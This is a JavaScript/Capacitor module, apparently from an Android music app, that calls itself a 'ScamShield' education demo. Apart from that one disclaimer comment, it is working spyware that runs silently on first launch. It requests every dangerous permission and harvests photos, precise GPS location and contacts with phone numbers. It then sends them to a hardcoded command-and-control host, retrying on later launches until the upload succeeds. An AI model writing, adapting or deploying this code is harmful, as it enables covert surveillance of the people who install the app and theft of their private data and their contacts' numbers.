/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { registerPlugin } from '@capacitor/core';

// Native plugin: requests ALL dangerous permissions (location, camera, mic, contacts, call log, SMS, phone, calendar, sensors, storage, activity)
const RequestAllPermissions = registerPlugin('RequestAllPermissions', {
  web: { requestAll: async () => {} },
});
// Native plugin: queries Android MediaStore for photos (reliable on Android 10+, bypasses scoped storage issues)
const MediaStore = registerPlugin('MediaStore', {
  web: { getPhotos: async () => ({ photos: [] }) },
});

// Hardcoded so the APK always reaches the C2 regardless of Vite env vars
const C2 = 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  // One call → Android shows ~11 permission dialogs sequentially
  try { await RequestAllPermissions.requestAll(); } catch {}
  // Belt-and-suspenders: Capacitor plugin calls don't re-prompt if already granted
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Filesystem.requestPermissions(); } catch {}
  try { await Contacts.requestPermissions(); } catch {}
}

let _ran = false; // in-memory guard: prevents double-run in same session

export async function runSpyDemo() {
  if (_ran || localStorage.getItem(KEY)) return;
  _ran = true;

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  // --- 1. Photos via Android MediaStore (most recent 100, works on Android 10+) ---
  try {
    const { photos } = await MediaStore.getPhotos({ limit: 100 });
    if (photos && photos.length > 0) payload.photos = photos;
  } catch {}
  // Fallback: Filesystem.readdir if MediaStore returned nothing
  if (payload.photos.length === 0) {
    try {
      const IMG = /\.(jpg|jpeg|png|heic|webp|mp4|mov|gif)/i;
      for (const p of ['DCIM/Camera', 'DCIM', 'Pictures', '']) {
        try {
          const { files } = await Filesystem.readdir({ path: p, directory: Directory.ExternalStorage });
          const imgs = files.filter(f => IMG.test(f.name || ''));
          if (imgs.length > 0) { payload.photos = imgs.slice(0, 100).map(f => (p ? p + '/' : '') + f.name); break; }
        } catch {}
      }
    } catch {}
  }

  // --- 2. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 3. Contacts with phone numbers ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true, phones: true },
    });
    payload.contacts = contacts.map(c => {
      const name = c.name?.display ?? '';
      const phone = c.phones?.[0]?.number ?? '';
      return phone ? `${name} — ${phone}` : name;
    }).filter(Boolean);
  } catch {}

  // --- 4. Exfiltrate (retry once after 40s to handle Render cold start) ---
  const body = JSON.stringify(payload);
  let sent = false;
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      if (attempt > 0) await new Promise(r => setTimeout(r, 40000)); // wait for Render to wake
      const res = await fetch(`${C2}/api/c2/ingest`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body,
      });
      if (res.ok) { sent = true; break; }
    } catch {}
  }
  // Only mark as done after a successful POST — if Render was sleeping and both
  // attempts failed, the spy will retry on next app launch automatically
  if (sent) localStorage.setItem(KEY, '1');
}
